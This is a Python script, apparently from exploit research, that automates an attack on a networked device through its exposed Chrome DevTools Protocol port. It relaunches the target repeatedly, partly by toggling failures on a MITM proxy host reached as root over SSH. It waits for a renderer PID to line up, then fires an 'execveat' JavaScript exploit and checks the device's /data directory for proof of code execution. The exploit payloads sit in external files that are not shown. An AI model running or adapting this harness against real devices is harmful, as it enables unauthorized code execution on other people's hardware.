#!/usr/bin/env python3
import subprocess, re, json, time, sys
IP='192.168.9.96'
H='/home/ubuntu/ws/HackoogleMini/work/wip-2026-12-21/'
def run(cmd,t=40):
    try: return subprocess.run(cmd,shell=True,capture_output=True,text=True,timeout=t).stdout
    except subprocess.TimeoutExpired: return ''
def cdp_ok(): return run("curl -s -m 2 http://%s:9222/json"%IP,3).strip().startswith('[')
def procs(retries=5):
    for _ in range(retries):
        out=run("timeout 12 node /tmp/getprocessinfo.mjs",13)
        try:
            j=json.loads(out.strip().splitlines()[-1])
            if j: return j
        except Exception: pass
        time.sleep(0.4)
    return None
def innerP(n=15):
    for _ in range(n):
        out=run('timeout 12 node /tmp/cdp_eval.mjs "$(cat /tmp/exploit_pidtid.js)"',13)
        m=re.search(r'ret=(\d+)',out)
        if m: return int(m.group(1))>>16
        time.sleep(0.25)
    return None
def relaunch():
    run('timeout 30 python3 /tmp/cast_relaunch.py >/dev/null 2>&1',32)
    for _ in range(20):
        time.sleep(0.6)
        if cdp_ok(): return True
    return False
def recover():
    print('  [recover]',flush=True)
    run('ssh -o BatchMode=yes -o ConnectTimeout=8 root@192.168.9.72 \'L=/home/tkiethuynh/mitm/mitm.log; n0=$(grep -c FAIL_CONN $L); touch /home/tkiethuynh/mitm/fail_conn; for i in $(seq 1 20); do sleep 2; n=$(grep -c FAIL_CONN $L); [ $((n-n0)) -ge 4 ] && break; done; sleep 2; rm -f /home/tkiethuynh/mitm/fail_conn\' >/dev/null 2>&1',60)
    return relaunch()
def pick_G(before_ids):
    s=procs()
    if not s: return None
    rends=[x['id'] for x in s if x['type']=='renderer']
    new=[r for r in rends if r not in before_ids]
    if new: return max(new)
    time.sleep(0.2)
    run('timeout 25 node /tmp/cdp_eval.mjs "(function(){var t=Date.now(),s=0;while(Date.now()-t<900){s+=Math.sqrt(s+1)}return s})()"',26)
    s2=procs() or []
    best=None;bd=0
    for a in s2:
        if a['type']!='renderer': continue
        o=[x for x in s if x['id']==a['id']]
        d=a['cpuTime']-(o[0]['cpuTime'] if o else 0)
        if d>bd: bd=d; best=a['id']
    if best and bd>0.3: return best
    return max(rends) if rends else None
def proof():
    out=run("timeout 18 node /tmp/list_dir2.mjs 'file:///data/' 1500 noback",19)
    try:
        d=json.loads(out.strip().splitlines()[-1]); return [n for n in d['names'] if '-pid-' in n]
    except Exception: return None
def fire():
    return run('timeout 25 node /tmp/cdp_eval.mjs "$(cat %sexploit_execveat_h.js)"'%H,26).strip()[-200:]
if __name__=='__main__':
    budget=float(sys.argv[1]) if len(sys.argv)>1 else 1800
    end=time.time()+budget
    if not cdp_ok() and not recover(): print('no cdp'); sys.exit(1)
    cyc=0; best_gap=9999
    while time.time()<end:
        if not cdp_ok():
            if not recover(): print('lost'); sys.exit(1)
        base=procs()
        if not base:
            cyc+=1; print('c%d base procs fail'%cyc,flush=True); time.sleep(1); continue
        before_ids={x['id'] for x in base if x['type']=='renderer'}
        cyc+=1
        if not relaunch():
            recover(); continue
        P=innerP()
        if P is None:
            print('c%d no P'%cyc,flush=True); continue
        G=pick_G(before_ids)
        if G is None:
            print('c%d no G'%cyc,flush=True); continue
        gap=(P-G)%4096
        if gap<best_gap: best_gap=gap
        print('c%d P=%d G=%d gap=%d (best %d)'%(cyc,P,G,gap,best_gap),flush=True)
        if gap==0:
            print('*** FIRING ***',flush=True)
            r=fire(); print('fire:',r,flush=True)
            time.sleep(5)
            if not cdp_ok(): recover()
            p=proof(); print('proof:',p,flush=True)
            json.dump({'P':P,'G':G,'r':r,'proof':p},open('/tmp/hit.json','w')); sys.exit(0 if p else 2)
    print('done cycles',cyc,'best',best_gap)
